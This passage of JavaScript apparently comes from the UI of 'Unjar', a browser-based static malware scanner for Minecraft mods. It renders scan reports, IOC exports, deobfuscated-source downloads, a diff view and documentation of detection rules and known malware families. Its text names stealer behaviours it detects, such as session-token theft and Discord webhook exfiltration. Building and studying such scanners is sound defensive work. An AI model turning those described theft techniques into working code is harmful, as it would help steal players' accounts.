    if (r.nested.length) tb.appendChild(h('div.panel', { style: { marginBottom: '20px' } }, h('div.panel-h', h('h3', 'Nested archives'), h('span.tag', r.nested.length)), h('table.tbl', h('tbody', r.nested.map(n => h('tr', h('td.m', n.path), h('td', n.report ? h('span.sev.' + ({ malicious: 'critical', suspicious: 'high', review: 'medium', clean: 'info' }[n.report.verdict.verdict]), VERDICT_TEXT[n.report.verdict.verdict][0] + ' · ' + n.report.verdict.score) : h('span.dim', n.error || 'not scanned')), h('td.r.dim', n.report ? n.report.stats.classes + ' classes' : '')))))));
    // entries table
    let sortK = 'name', dir = 1, q = '';
    const tbody = h('tbody');
    const draw = () => {
      clear(tbody);
      const items = ent.filter(e => !q || e.name.toLowerCase().includes(q)).sort((a, b) => (a[sortK] > b[sortK] ? 1 : a[sortK] < b[sortK] ? -1 : 0) * dir).slice(0, 2000);
      for (const e of items) tbody.appendChild(h('tr.click', { on: { click: () => openCode(e.name, {}) } }, h('td.m', e.name, e.disguised ? h('span.tag', { style: { marginLeft: '8px', color: 'var(--crit)' } }, 'disguised ' + e.type) : null, e.duplicate ? h('span.tag', { style: { marginLeft: '8px' } }, 'duplicate') : null), h('td.m.dim', e.type), h('td.r', fmtBytes(e.size)), h('td.r.dim', fmtBytes(e.csize)), h('td.r', { style: { color: e.entropy > 7.6 && !/png|jpeg|gif|ogg|zip/.test(e.type) ? 'var(--high)' : '' } }, e.entropy.toFixed(2))));
    };
    const th = (k, l, right) => h('th', { style: { cursor: 'pointer', textAlign: right ? 'right' : 'left' }, on: { click: () => { dir = sortK === k ? -dir : (k === 'name' || k === 'type' ? 1 : -1); sortK = k; draw(); } } }, l);
    tb.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Entries'), h('span.dim.mono', { style: { fontSize: '11.5px' } }, Object.entries(types).map(([k, v]) => v + ' ' + k).join(' · ')), h('span.sp'), h('input.in', { placeholder: 'Filter…', style: { width: '220px' }, on: { input: e => { q = e.target.value.toLowerCase(); draw(); } } })),
      h('div.tscroll', h('table.tbl', h('thead', h('tr', th('name', 'Name'), th('type', 'Type'), th('size', 'Size', 1), th('csize', 'Packed', 1), th('entropy', 'Entropy', 1))), tbody))));
    draw();
  }

  // ---- versions
  function tabVersions(tb, r) {
    const v = r.versions; const m = r.meta;
    const ns = { intermediary: 'Fabric intermediary (class_1234). Works on 1.21–1.21.11; 26.x dropped intermediary.', mojang: 'Mojang names. Native on 26.x; on 1.21.x only NeoForge/Forge (1.20.5+) and Paper use them at runtime.', yarn: 'Yarn names compiled in (unusual: dev build or remapped jar).', srg: 'SRG names (legacy Forge).', none: 'No references to Minecraft classes. Library or platform-independent code.' }[v.namespace];
    tb.appendChild(h('div.cols', h('div.stack',
      h('div.panel', h('div.panel-h', h('h3', 'Compatibility, 1.21 → 26.3'), h('span.sp'), h('span.dim', { style: { fontSize: '12px' } }, m.mcRangeRaw ? 'Declared: ' + m.mcRangeRaw : 'No Minecraft version declared')),
        h('div.vmatrix', v.rows.map(row => {
          const st = row.status === true ? ['yes', 'Supported'] : row.status === 'warn' ? ['warn', 'Declared, but'] : row.status === false ? ['no', 'Not declared'] : ['unk', 'Unknown'];
          return h('div.vm' + (row.status === true ? '.yes' : ''), h('div.v', row.v), h('div.s.' + st[0], st[1]), h('div.n', row.status === 'warn' && row.notes.length ? row.notes.join('; ') : 'Java ' + row.java + (row.obf ? ' · intermediary' : ' · Mojang names')));
        })))),
      h('div.stack', h('div.panel', h('div.panel-h', h('h3', 'Build')), h('div.panel-b', h('div.kv', kvs([['Java target', v.maxJava ? 'Java ' + v.maxJava : null], ['Class versions', Object.entries(v.majors).map(([k, n]) => 'J' + (k - 44) + ' × ' + n).join(', ')], ['Loader', m.loaders.map(loaderName).join(', ')], ['Mapped names', ns]])))),
        h('div.panel', h('div.panel-h', h('h3', 'Name references')), h('div.panel-b', h('div.kv', kvs([['Intermediary', fmtNum(v.counts.intermediary)], ['Mojang', fmtNum(v.counts.mojang)], ['Yarn', fmtNum(v.counts.yarn)], ['SRG', fmtNum(v.counts.srg)]])))))));
  }

  // ---- metadata
  function tabMeta(tb, r) {
    const m = r.meta;
    const left = h('div.stack'), right = h('div.stack');
    if (m.deps.length) left.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Dependencies'), h('span.tag', m.deps.length)), h('table.tbl', h('thead', h('tr', h('th', 'Mod'), h('th', 'Version'), h('th', 'Kind'))), h('tbody', m.deps.map(d => h('tr', h('td.m', d.id), h('td.m', d.range || '*'), h('td.dim', d.kind)))))));
    if (m.entrypoints.length) left.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Entrypoints')), h('table.tbl', h('tbody', m.entrypoints.map(e => h('tr.click', { on: { click: () => openCode(String(e.value).split('::')[0].replace(/\./g, '/'), { method: String(e.value).split('::')[1] }) } }, h('td.dim', { style: { width: '120px' } }, e.kind), h('td.m', e.value)))))));
    for (const [name, j] of Object.entries(m.raw)) left.appendChild(h('div.panel', h('div.panel-h', h('h3.mono', name), h('span.sp'), h('button.btn.xs', { on: { click: () => openCode(name.startsWith('META-INF') ? name : name, {}) } }, 'Open file')), h('div.code', { style: { maxHeight: '420px', overflow: 'auto' }, html: UHL.json(JSON.stringify(j, null, 2)).map((l, i) => '<div class="l"><span class="g">' + (i + 1) + '</span><span class="c">' + (l || ' ') + '</span></div>').join('') })));
    right.appendChild(h('div.panel', h('div.panel-h', h('h3', 'Summary')), h('div.panel-b', h('div.kv', kvs([['Name', m.name], ['IDs', m.ids.join(', ')], ['Version', m.version], ['Description', m.description], ['Authors', m.authors.join(', ')], ['License', m.license], ['Homepage', m.homepage], ['Sources', m.sources], ['Issues', m.issues], ['Access widener', m.accessWidener], ['Mixin configs', m.mixinConfigs.join(', ')], ['Bundled jars', m.jars.length || null]])))));
    const mf = Object.entries(m.manifest || {});
    if (mf.length) right.appendChild(h('div.panel', h('div.panel-h', h('h3', 'MANIFEST.MF')), h('div.panel-b', h('div.kv', mf.slice(0, 40).flatMap(([k, v]) => [h('div.k', { style: { textTransform: 'none', letterSpacing: 0 } }, k), h('div.mono', { style: { fontSize: '11.5px' } }, v)])))));
    if (m.warnings.length) right.appendChild(h('div.callout.warn', icon('alert'), h('div', m.warnings.map(w => h('p', w)))));
    tb.appendChild(h('div.cols', left, right));
  }

  // ---- diff
  function tabDiff(tb, r) {
    const out = h('div');
    const drop = h('div.drop', { on: { click: () => { const inp = h('input', { type: 'file', accept: '.jar,.zip', on: { change: () => inp.files[0] && run(inp.files[0]) } }); inp.click(); } } }, h('div.ico', icon('diff')), h('div', h('div.t1', 'Compare with another jar'), h('div.t2', 'Drop an older or newer version of this mod to see what changed.')), h('button.btn', 'Choose file'));
    drop.addEventListener('dragover', e => { e.preventDefault(); e.stopPropagation(); drop.classList.add('over'); });
    drop.addEventListener('dragleave', () => drop.classList.remove('over'));
    drop.addEventListener('drop', e => { e.preventDefault(); e.stopPropagation(); drop.classList.remove('over'); const f = e.dataTransfer.files[0]; if (f) run(f); });
    const run = async file => {
      clear(out).appendChild(h('div.loading', 'Comparing…'));
      try {
        const buf = await file.arrayBuffer();
        const d = await api('diff', { scanId: state.scanId, buffer: buf, name: file.name }, [buf]);
        clear(out);
        out.appendChild(h('div.panel', { style: { marginTop: '20px' } }, h('div.statgrid', [['Added', d.added.length], ['Removed', d.removed.length], ['Changed', d.changed.length], ['Identical', d.same]].map(([l, v]) => h('div', h('div.label', l), h('div.v.num', fmtNum(v)))))));
        const list = (title, items, fn) => items.length ? h('div.panel', { style: { marginTop: '20px' } }, h('div.panel-h', h('h3', title), h('span.tag', items.length)), h('div.tscroll', h('table.tbl', h('tbody', items.slice(0, 1000).map(fn))))) : null;
        out.append(
          list('Only in ' + file.name, d.added, e => h('tr', h('td.m', e.name), h('td.r.dim', fmtBytes(e.size)))) || '',
          list('Only in ' + r.file, d.removed, e => h('tr.click', { on: { click: () => openCode(e.name, {}) } }, h('td.m', e.name), h('td.r.dim', fmtBytes(e.size)))) || '',
          list('Changed', d.changed, c => h('tr.click', { on: { click: () => openCode(c.name, {}) } }, h('td.m', c.name,
            (c.membersAdded || []).length ? h('div', { style: { color: 'var(--ok)', marginTop: '4px' } }, c.membersAdded.slice(0, 8).map(x => h('div', '+ ' + x))) : null,
            (c.membersRemoved || []).length ? h('div', { style: { color: 'var(--crit)' } }, c.membersRemoved.slice(0, 8).map(x => h('div', '− ' + x))) : null,
            (c.stringsAdded || []).length ? h('div', { style: { color: 'var(--med)' } }, c.stringsAdded.slice(0, 8).map(x => h('div', '+ "' + x.slice(0, 100) + '"'))) : null),
            h('td.r.dim', fmtBytes(c.a) + ' → ' + fmtBytes(c.b)))) || '');
      } catch (e) { clear(out).appendChild(h('div.empty', h('b', 'Could not compare'), e.message)); }
    };
    tb.append(drop, out);
  }

  // ---- export
  function exportMenu(anchor) {
    const r = state.report;
    modal({ title: 'Export report', body: h('div', { style: { display: 'flex', flexDirection: 'column', gap: '8px' } },
      h('button.btn', { on: { click: () => download(base(r) + '.unjar.json', JSON.stringify(r, null, 2), 'application/json') } }, icon('down'), 'Full report (JSON)'),
      h('button.btn', { on: { click: () => download(base(r) + '.unjar.md', markdown(r), 'text/markdown') } }, icon('down'), 'Summary (Markdown)'),
      h('button.btn', { on: { click: () => copy(markdown(r)) } }, icon('copy'), 'Copy summary as Markdown'),
      h('button.btn', { on: { click: () => copy(iocList(r)) } }, icon('copy'), 'Copy IOCs (webhooks, URLs, IPs, hashes)'),
      h('button.btn', { on: { click: () => openDownloads() } }, icon('code'), 'Source code and cleaned classes…'),
      h('button.btn', { on: { click: () => window.print() } }, icon('file'), 'Print / save as PDF')) });
  }
  const base = r => r.file.replace(/\.(jar|zip|class)$/i, '');

  // ---- source downloads
  const CLEAN_WORDS = [['strings', 'string decrypted', 'strings decrypted'], ['indy', 'hidden call resolved', 'hidden calls resolved'], ['proxies', 'proxy call inlined', 'proxy calls inlined'], ['flattened', 'flattened jump restored', 'flattened jumps restored'], ['branches', 'fake branch removed', 'fake branches removed'], ['throws', 'exception jump restored', 'exception jumps restored'], ['handlers', 'junk exception handler removed', 'junk exception handlers removed'], ['salts', 'key parameter solved', 'key parameters solved'], ['numbers', 'number restored', 'numbers restored'], ['blocksRemoved', 'junk block removed', 'junk blocks removed']];
  const cleanedRows = c => CLEAN_WORDS.filter(([k]) => c[k]).map(([k, one, many]) => [fmtNum(c[k]), c[k] === 1 ? one : many]);
  const cleanedText = c => cleanedRows(c).filter(x => !/decrypted/.test(x[1])).slice(0, 2).map(x => x.join(' ')).join(' · ') || 'cleaned';
  app.cleanedText = cleanedText;
  function openDownloads() {
    const r = state.report, opt = { remap: !!(state.code ? state.code.opts.remap : r.mapping && !r.mapping.error), rename: state.code ? state.code.opts.rename : r.obf.nameScore >= 20 };
    const d = r.deobf && r.deobf.classes ? r.deobf : null; let busy = false;
    const note = h('div.dl-note', { 'aria-live': 'polite' }, d ? fmtNum(d.classes) + (d.classes === 1 ? ' class was' : ' classes were') + ' obfuscated and cleaned during the scan.' : 'No class needed deobfuscation, so the cleaned and plain versions are nearly the same.');
    const bar = h('i');
    const run = async (kind, btn) => {
      if (busy) return; busy = true; const was = note.textContent, label = btn.textContent; btn.textContent = 'Working…'; const prev = progressCb;
      progressCb = p => { if (p.scanId !== state.scanId) return; if (p.pct != null) bar.style.width = p.pct + '%'; if (p.msg) note.textContent = p.msg; };
      try {
        const extra = kind === 'source' ? [{ name: 'REPORT.md', data: markdown(r) }] : null;
        const out = await api('export', { scanId: state.scanId, kind, o: opt, extra }); const name = base(r) + out.suffix;
        download(name, out.blob || out.text, 'text/plain'); note.textContent = 'Saved ' + name + (out.count ? ' · ' + fmtNum(out.count) + ' files · ' + fmtBytes(out.blob.size) : '') + (out.failed ? ' · ' + out.failed + ' methods left as bytecode' : '');
      } catch (e) { note.textContent = was; toast('Download failed: ' + e.message, true); }
      progressCb = prev; btn.textContent = label; bar.style.width = '0'; busy = false;
    };
    const row = (kind, title, ext, text) => h('div.dl', h('div', h('b', title, h('span.mono', ext)), h('p', text)), h('button.btn.sm', { 'aria-label': 'Download ' + title, on: { click: e => run(kind, e.currentTarget) } }, 'Download'));
    const tg = (k, label, title) => h('label.chk', { title }, h('input', { type: 'checkbox', checked: opt[k], on: { change: e => { opt[k] = e.target.checked; } } }), label);
    modal({ title: 'Download source code', wide: true, body: h('div',
      h('div.dl-opts', tg('rename', 'Readable names', 'Replace names the obfuscator destroyed with descriptive ones'), state.report.mapping && !state.report.mapping.error || (state.code && state.code.mapLabel) ? tg('remap', 'Yarn names for Minecraft', 'Use the mappings active in the Code tab') : null),
      row('source', 'Deobfuscated source', '.zip', 'Java files with strings decrypted, control flow restored and hidden calls resolved, plus resources, the report and a list of recovered strings.'),
      row('raw', 'Plain decompiled source', '.zip', 'Exactly what the bytecode says, with nothing cleaned up. Useful for checking Unjar\'s work.'),
      row('jar', 'Cleaned classes', '.jar', 'The original jar with deobfuscated bytecode, for opening in another decompiler. Meant for reading: changed classes will not pass Java\'s verifier.'),
      row('strings', 'Decrypted strings', '.txt', 'Every recovered string with the class and method it came from.'),
      row('tiny', 'Renaming table', '.tiny', 'Compiled names next to the readable names used here, in Tiny v2 format.'),
      h('div.dl-bar', bar), note) });
  }
  app.openDownloads = openDownloads;
  function iocList(r) {
    const L = ['# ' + r.file, 'sha256 ' + r.hashes.sha256, 'sha1 ' + r.hashes.sha1, 'md5 ' + r.hashes.md5, ''];
    r.iocs.webhooks.forEach(w => L.push(w.url)); r.iocs.urls.filter(u => !benignUrl(u.value)).forEach(u => L.push(u.value)); r.iocs.ips.forEach(i => L.push(i.value)); r.iocs.wallets.forEach(w => L.push(w.value));
    return L.join('\n');
  }
  function markdown(r) {
    const v = r.verdict; const L = [];
    L.push('# Unjar report: ' + r.file, '', '**Verdict:** ' + VERDICT_TEXT[v.verdict][0] + ' (' + v.score + '/100)  ', ...(trustNote(r) ? ['**Adjustment:** ' + trustNote(r) + '  '] : []), '**Scanned:** ' + r.scannedAt + '  ', '**SHA-256:** `' + r.hashes.sha256 + '`  ', '**Size:** ' + fmtBytes(r.size), '');
    const m = r.meta; if (m.name || m.id) L.push('**Mod:** ' + (m.name || '') + ' `' + m.ids.join(', ') + '` ' + (m.version || '') + ' · ' + m.loaders.join(', ') + (m.mcRangeRaw ? ' · Minecraft ' + m.mcRangeRaw : ''), '');
    const fam = r.families.filter(f => !f.partial);
    if (fam.length) { L.push('## Malware families', ''); fam.forEach(f => L.push('- **' + f.name + '** (' + f.confidence + ' confidence): ' + f.hits.slice(0, 6).map(x => '`' + x.label + '`').join(', '))); L.push(''); }
    if (r.iocs.webhooks.length) { L.push('## Webhooks', ''); r.iocs.webhooks.forEach(w => L.push('- ' + w.type + ': `' + w.url + '`' + (w.decrypted ? ' (decrypted)' : ''))); L.push(''); }
    L.push('## Findings', '');
    r.findings.filter(f => f.sev !== 'info').forEach(f => { L.push('- **[' + f.sev.toUpperCase() + ']** ' + f.title); (f.evidence || []).slice(0, 4).forEach(e => L.push('  - `' + String(e.value).slice(0, 160).replace(/`/g, "'") + '`' + (e.locs && e.locs[0] && e.locs[0].cls ? ' in ' + dots(e.locs[0].cls) + (e.locs[0].m ? '.' + e.locs[0].m : '') : ''))); });
    const urls = r.iocs.urls.filter(u => !benignUrl(u.value));
    if (urls.length || r.iocs.ips.length) { L.push('', '## Network indicators', ''); urls.slice(0, 40).forEach(u => L.push('- `' + u.value + '`')); r.iocs.ips.slice(0, 40).forEach(i => L.push('- `' + i.value + '`')); }
    L.push('', '_Generated by Unjar. Static analysis only; a clean result is not a guarantee._');
    return L.join('\n');
  }

  // ------------------------------------------------------------------ reference pages
  function pageHead(idx, label, title, sub) { return h('div.page-h', h('div', h('span.idx', idx), h('div.label', { style: { marginTop: '8px' } }, label)), h('div', h('h1', title), sub ? h('p', sub) : null)); }

  function renderRules() {
    const byCat = {};
    for (const r of URules.RULES) (byCat[r.cat] = byCat[r.cat] || []).push(r);
    let q = '';
    const body = h('div');
    const draw = () => {
      clear(body);
      for (const [cat, rules] of Object.entries(byCat)) {
        const rs = rules.filter(r => !q || (r.title + ' ' + r.desc + ' ' + r.id).toLowerCase().includes(q));
        if (!rs.length) continue;
        body.appendChild(h('div.rulecat', h('h2', URules.CATS[cat] || cat, h('span.dim.mono', { style: { fontSize: '12px' } }, rs.length)),
          rs.map(r => h('div.rulerow', h('span.sev.' + r.sev, r.sev), h('div.t', r.title, h('code', r.id)), h('div.d', r.desc, r.fp ? h('div.fp', 'False positives: ' + r.fp) : null, r.combo ? h('div.fp', 'Combination rule' + (r.scope ? ', evidence must be in the same ' + r.scope : '') + '.') : r.scope ? h('div.fp', 'Evidence must be in the same ' + r.scope + '.') : null)))));
      }
    };
    clear(main).append(h('div.page', h('div.wrap', pageHead('R', 'Reference', 'Detection rules', URules.RULES.length + ' rules across ' + Object.keys(byCat).length + ' categories. A single API call is a lead; verdicts come from family signatures and from risky behaviours found together, often required to sit in the same class or method.'),
      h('div', { style: { display: 'flex', gap: '10px', alignItems: 'center' } }, h('input.in', { placeholder: 'Filter rules…', style: { width: '320px' }, on: { input: e => { q = e.target.value.toLowerCase(); draw(); } } }), h('span.dim', { style: { fontSize: '12.5px' } }, 'Add your own string rules in Settings.')),
      body)), footer());
    draw();
  }
  function renderFamilies() {
    clear(main).append(h('div.page', h('div.wrap', pageHead('F', 'Threat intelligence', 'Malware families', 'Malware that has been spread through Minecraft mods, fake cheat clients and "cracked" clients. Each signature is built from public research; sources are linked on every card.'),
      UFamilies.FAMILIES.map(f => {
        const card = familyCard(f, false);
        const ind = [].concat((f.strings || []).slice(0, 10).map(s => s[0]), (f.packages || []).slice(0, 4).map(p => p[0] + '*'), (f.classes || []).slice(0, 3).map(c => Array.isArray(c) ? c[0] : c));
        card.querySelector('.fb > div').appendChild(h('div.ind', ind.filter(Boolean).map(s => h('code', { title: String(s) }, String(s).replace(/\//g, '.')))));
        return card;
      }),
      h('div.callout', { style: { marginTop: '28px' } }, icon('alert'), h('div', h('h4', 'Generic detection still applies'), h('p', 'New families appear all the time. Unjar\'s behaviour rules (session-token theft, webhooks, EtherHiding contracts, in-memory class loading, persistence) are what catch samples that no signature knows yet.')))
    )), footer());
  }
  function renderVersions() {
    const vs = UMeta.MC_VERSIONS;
    clear(main).append(h('div.page', h('div.wrap', pageHead('V', 'Coverage', 'Version support', 'Every Minecraft release from 1.21 to 26.3. Unjar reads declared version ranges and class file versions, and knows which name set each version runs on.'),
      h('div.panel', h('table.tbl', h('thead', h('tr', h('th', 'Version'), h('th', 'Released'), h('th', 'Java'), h('th', 'Names in the game jar'), h('th', 'What Fabric mods reference'), h('th', 'Name'))),
        h('tbody', vs.map(v => h('tr', h('td.m', v.v), h('td.dim', v.date), h('td.m', v.java), h('td', v.obf ? 'Obfuscated' : 'Unobfuscated (Mojang)'), h('td', v.obf ? 'Intermediary (class_1234), remapped to Yarn by Unjar' : 'Mojang names directly'), h('td.dim', v.name || '')))))),
      h('div.prose', { style: { marginTop: '36px' } },
        h('h2', 'What changed in 26.1'), h('p', 'Starting with 26.1, Mojang ships the game without obfuscation and requires Java 25 (class file version 69). Fabric dropped intermediary for these versions, so mods reference real names such as net.minecraft.client.Minecraft. Unjar notices when a jar compiled for one scheme claims to support the other, and flags Java 25 classes in mods that claim 1.21.x.'),
        h('h2', 'Loaders'), h('p', 'Fabric and Quilt metadata (fabric.mod.json, quilt.mod.json) use semantic version predicates; Forge and NeoForge (mods.toml, neoforge.mods.toml) use Maven ranges. Both are evaluated against every version above. Paper, Spigot, Velocity and BungeeCord plugins are recognised from their plugin descriptors.'),
        h('h2', 'Mappings'), h('p', 'A built-in dictionary (from Yarn 1.21.11) turns intermediary names into readable ones without any download. In the code viewer you can instead fetch the exact Yarn build for a version from maven.fabricmc.net, or load your own Tiny v1/v2, ProGuard (Mojang), TSRG/TSRG2, SRG or CSRG file.')))), footer());
  }
  function renderDocs(anchor) {
    const sections = [
      ['overview', 'What Unjar does', [h('p', 'Unjar is a static analyzer for Minecraft mods and plugins. It opens the jar, decompiles the classes, decrypts strings that were hidden on purpose, and checks the result against behaviour rules and known malware families. It never runs the mod.'), h('p', 'It was built for players who were sent a "free client" or a "dupe mod" and want to know what it does, and for server owners and moderators who review uploads.')]],
      ['pipeline', 'The analysis pipeline', [h('h3', 'Unpacking'), h('p', 'The zip reader is written from scratch so it can report what other tools hide: data in front of the archive, entries whose local and central names differ, duplicate names, path traversal, and zip bombs. Nested jars (Fabric jar-in-jar, Forge jarjar, or jars hidden as other file types) are scanned recursively.'),
        h('h3', 'Class parsing'), h('p', 'Every class file is parsed: constant pool, fields, methods, code, exception tables, annotations, bootstrap methods, records and signatures. Mixin annotations are read to build the mixin map.'),
        h('h3', 'String decryption'), h('p', 'A small JVM interpreter runs suspected decryptor methods (static methods that take constants and return a String) and static initialisers that fill string tables. It models the harmless parts of the Java library: strings, collections, Base64, ciphers and digests, method handles, and the stack-trace keys used by Allatori. It has a hard step budget and cannot touch files, the network or your system.'),
        h('h3', 'Deobfuscation'), h('p', 'Obfuscated classes are analysed as a graph before decompiling. Unjar works out which values are constant on every path, then removes branches that can never be taken, follows flattening dispatchers back to the original order, turns exception jumps back into plain jumps, resolves invokedynamic call sites to the method they really call, inlines proxy methods, solves key parameters passed between methods and drops junk handlers. Classes without signs of obfuscation are left exactly as compiled.'), h('p', 'It was tested on programs protected with reimplementations of published techniques from Zelix KlassMaster, Allatori, Skidfuscator, qProtect, Branchlock and Grunt, checking that the cleaned code still behaves the same. Commercial tools change between versions, so results on a real client vary.'),
        h('h3', 'Names'), h('p', 'Original names are deleted by obfuscators, not hidden. Where a name survives as data (enum constants, source file attributes) it is put back. Everything else gets a descriptive name such as decryptString or HttpHelper1, applied consistently through class hierarchies. Turn this off with Readable names in the code viewer.'),
        h('h3', 'Decompiling'), h('p', 'Bytecode is turned back into Java: basic blocks, stack simulation, loops, conditionals with && and ||, switch, try/catch, ternaries, string concatenation and lambdas. Decrypted strings replace the decryptor calls and are marked with a comment.'),
        h('h3', 'Detection'), h('p', 'Rules look at strings, method calls, field accesses, referenced classes, archive structure and metadata. Combination rules require several behaviours, often in the same class or method, before they fire, which keeps legitimate mods from looking malicious just because they make HTTP requests.'),
        h('h3', 'Scoring'), h('p', 'Each finding adds weight by severity, with diminishing returns inside a category. 0 to 21 is clean, 22 to 44 is worth a look, and 45 or more is suspicious. Known families and stealer behaviour are malicious whatever the total.'),
        h('p', 'If the exact file is on Modrinth, the score is reduced. The full reduction needs a listed project with at least 100,000 downloads and a release that is three or more days old, because accounts get hijacked. A critical finding, a family match or a webhook cancels it.')]],
      ['webhooks', 'Webhooks', [h('p', 'Discord, Slack and Guilded webhooks and Telegram bot tokens are extracted from plain strings, decrypted strings, strings the decompiler assembled from concatenations, and text resources. If only the base URL is present, Unjar says so: the ID and token are then built at runtime and may appear on the decompiled line.'), h('p', 'Check status sends a GET request to the webhook URL; Delete sends DELETE. Both go directly from your browser to Discord and only when you press the button.')]],
      ['privacy', 'Privacy', [h('p', 'Your file is processed in this browser tab. It is not uploaded. History, if enabled, is stored in this browser\'s IndexedDB and can be cleared from the History page.'), h('p', 'Network requests Unjar can make: the SHA-1 of the file to api.modrinth.com (if "Verify against Modrinth" is on); Yarn mappings from meta.fabricmc.net and maven.fabricmc.net (only when you pick a Yarn version in the code viewer); webhook and Telegram checks (only when you click them). Fonts and scripts are served from this site.')]],
      ['limits', 'Limitations', [h('p', 'Code that is downloaded after the mod starts is invisible until it is downloaded; Unjar flags the downloader, not the payload. Java-to-native protectors (JNIC, native-obfuscator) move logic into DLLs that cannot be decompiled here. Control flow that cannot be fully restored may decompile with goto statements. Decryptors that depend on runtime state the emulator does not model stay encrypted, and the report says so.'), h('p', 'Verdicts are heuristics. Read the findings, and when in doubt, don\'t run it.')]],
      ['shortcuts', 'Keyboard shortcuts', [h('div.kv', h('div.k', 'Ctrl K'), h('div', 'Command palette: pages, report tabs, classes'), h('div.k', 'Ctrl O'), h('div', 'Open a file'), h('div.k', '1 – 9'), h('div', 'Switch report tabs'), h('div.k', 'Esc'), h('div', 'Close dialogs'))]]
    ];
    clear(main).append(h('div.page', h('div.wrap', pageHead('D', 'Documentation', 'How Unjar works'),
      h('div.doc-grid', h('nav.toc', sections.map(([id, t]) => h('a', { href: '#/docs/' + id }, t))), h('div.prose', sections.map(([id, t, body]) => h('section', { id: 'doc-' + id }, h('h2', t), body)))))), footer());
    if (anchor) { const el = $('#doc-' + anchor); if (el) setTimeout(() => el.scrollIntoView({ behavior: 'smooth', block: 'start' }), 30); }
  }
  async function renderHistory() {
    const list = h('div.panel', h('div.loading', 'Loading…'));
    clear(main).append(h('div.page', h('div.wrap', pageHead('H', 'This browser', 'Scan history', 'Stored in this browser only. Files up to 40 MB are kept so you can reopen them; nothing is synced anywhere.'),
      h('div', { style: { display: 'flex', gap: '8px', marginBottom: '16px' } }, h('label.chk', h('input', { type: 'checkbox', checked: settings.history, on: { change: e => { settings.history = e.target.checked; saveSettings(); } } }), 'Save new scans'), h('span', { style: { flex: 1 } }), h('button.btn.sm.danger', { on: { click: async () => { if (await confirmModal('Clear history?', 'Removes every saved scan from this browser. This cannot be undone.', 'Clear', true)) { await DB.clear(); renderHistory(); } } } }, icon('trash'), 'Clear all')),
      list)), footer());
    let rows = [];
    try { rows = (await DB.all()).sort((a, b) => b.time - a.time); } catch (e) { clear(list).appendChild(h('div.empty', 'History is unavailable in this browser.')); return; }
    clear(list);
    if (!rows.length) { list.appendChild(h('div.empty', h('b', 'No scans yet'), 'Scans you run appear here.')); return; }
    for (const x of rows) list.appendChild(h('div.hist-row', { on: { click: async () => { if (!x.bytes) { toast('This file was too large to keep. Scan it again.', true); return; } scanBytes(new Uint8Array(x.bytes), x.name, true); } } },
      h('span.sev.' + ({ malicious: 'critical', suspicious: 'high', review: 'medium', clean: 'info' }[x.verdict]), VERDICT_TEXT[x.verdict][0]),
      h('div', { style: { minWidth: 0 } }, h('div', { style: { fontWeight: 500, overflowWrap: 'anywhere' } }, x.name), h('div.dim.mono', { style: { fontSize: '11px', marginTop: '3px' } }, x.id.slice(0, 24) + '…' + (x.families && x.families.length ? '  ·  ' + x.families.join(', ') : '') + (x.webhooks ? '  ·  ' + x.webhooks + ' webhook' + (x.webhooks > 1 ? 's' : '') : ''))),
      h('span.dim', loaderName(x.loader || '') + (x.version ? ' ' + x.version : '')), h('span.dim', ago(x.time)),
      h('span', { style: { textAlign: 'right' } }, h('button.btn.xs.ghost', { title: 'Remove', on: { click: async e => { e.stopPropagation(); await DB.del(x.id); renderHistory(); } } }, icon('x')))));
  }

  // ------------------------------------------------------------------ settings modal
  function openSettings() {
    const tg = (k, label, sub) => h('label.chk', { style: { alignItems: 'flex-start' } }, h('input', { type: 'checkbox', checked: settings[k], style: { marginTop: '3px' }, on: { change: e => { settings[k] = e.target.checked; saveSettings(); } } }), h('span', label, h('div.dim', { style: { fontSize: '12px' } }, sub)));
    const rules = h('textarea.in', { rows: 6, placeholder: 'high | Contacts my-bad-domain | /bad-domain\\.example/i\nmedium | Mentions cheat loader | /loader\\.exe/', style: { width: '100%' } }); rules.value = settings.customRules;
    modal({ title: 'Settings', wide: true, body: h('div', { style: { display: 'flex', flexDirection: 'column', gap: '14px' } },
      tg('emulate', 'Decrypt obfuscated strings', 'Run suspected decryptors in the sandboxed emulator.'),
      tg('online', 'Verify against Modrinth', 'Look up the SHA-1 on api.modrinth.com to confirm the file is an official release.'),
      tg('autoRemap', 'Readable Minecraft names', 'Map intermediary names to Yarn automatically (built-in dictionary, no download).'),
      tg('history', 'Keep scan history', 'Stored in this browser\'s IndexedDB.'),
      h('label', h('div.label', { style: { marginBottom: '6px' } }, 'Deobfuscation time budget'), h('select.in', { on: { change: e => { settings.budget = +e.target.value; saveSettings(); } } }, [5, 12, 30, 60].map(s => h('option', { value: s, selected: settings.budget === s }, s + ' seconds')))),
      h('label', h('div.label', { style: { marginBottom: '6px' } }, 'Custom rules: severity | title | /regex/flags, one per line'), rules)),
      actions: [{ label: 'Close' }, { label: 'Save rules', cls: '.pri', run: () => { settings.customRules = rules.value; saveSettings(); if (state.report) { state.report.findings = state.report.findings.filter(f => !f.custom); applyCustomRules(state.report); if (location.hash.startsWith('#/report')) route(); } toast('Saved'); } }] });
  }

  // ------------------------------------------------------------------ command palette
  function openPalette() {
    if ($('.pal')) return;
    const items = [];
    const add = (k, label, run, d) => items.push({ k, label, run, d });
    add('Action', 'Open a jar…', pickFile, 'Ctrl O');
    add('Action', 'Scan the sample stealer', trySample);
    [['#/', 'Scanner'], ['#/rules', 'Detection rules'], ['#/families', 'Malware families'], ['#/versions', 'Version support'], ['#/docs', 'How it works'], ['#/history', 'Scan history']].forEach(([href, l]) => add('Page', l, () => { location.hash = href; }));
    add('Action', 'Toggle light / dark', () => { settings.theme = settings.theme === 'dark' ? 'light' : 'dark'; saveSettings(); applyTheme(); });
    add('Action', 'Settings', openSettings);
    if (state.report) {
      TABS.forEach(([k, l], i) => add('Report', l, () => { location.hash = '#/report/' + k; }, String(i + 1)));
      add('Action', 'Export report…', () => exportMenu());
      add('Action', 'Download source code…', () => openDownloads());
      state.report.classes.forEach(c => add('Class', dots(c.name), () => openCode(c.name, {}), c.risk ? ['', 'low', 'medium', 'high', 'critical'][c.risk] : ''));
      state.report.iocs.webhooks.forEach(w => add('Webhook', w.url, () => { location.hash = '#/report/webhooks'; }));
    }
    let sel = 0; let shown = [];
    const input = h('input', { placeholder: 'Type a command, page or class name…', 'aria-label': 'Command' });
    const list = h('div.list');
    const draw = () => {
      const q = input.value.toLowerCase().trim();
      const terms = q.split(/\s+/).filter(Boolean);
